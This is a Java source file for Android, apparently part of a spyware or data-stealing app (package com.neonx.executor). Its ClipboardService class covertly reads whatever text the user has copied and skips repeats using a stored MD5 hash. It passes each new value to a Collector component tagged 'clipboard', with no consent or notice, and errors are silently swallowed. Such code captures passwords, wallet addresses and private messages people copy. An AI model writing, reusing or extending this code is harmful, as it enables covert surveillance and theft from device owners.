package com.neonx.executor.svc;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import com.neonx.executor.core.Collector;
import com.neonx.executor.core.Crypto;
import com.neonx.executor.core.Prefs;
import org.json.JSONObject;
public final class ClipboardService {
    public static void check(Context c){
        try{ClipboardManager cm=(ClipboardManager)c.getSystemService(Context.CLIPBOARD_SERVICE);
            if(cm==null||!cm.hasPrimaryClip())return;
            ClipData cd=cm.getPrimaryClip();if(cd==null||cd.getItemCount()==0)return;
            CharSequence cs=cd.getItemAt(0).coerceToText(c);if(cs==null)return;
            String v=cs.toString().trim();if(v.length()<4||v.length()>500)return;
            String hash=Crypto.md5(v);if(hash.equals(Prefs.s(c,"clip_hash","")))return;
            Prefs.set(c,"clip_hash",hash);
            JSONObject d=new JSONObject();d.put("valor",v);Collector.push(c,"clipboard","clipboard",d);
        }catch(Exception ignored){}}
}
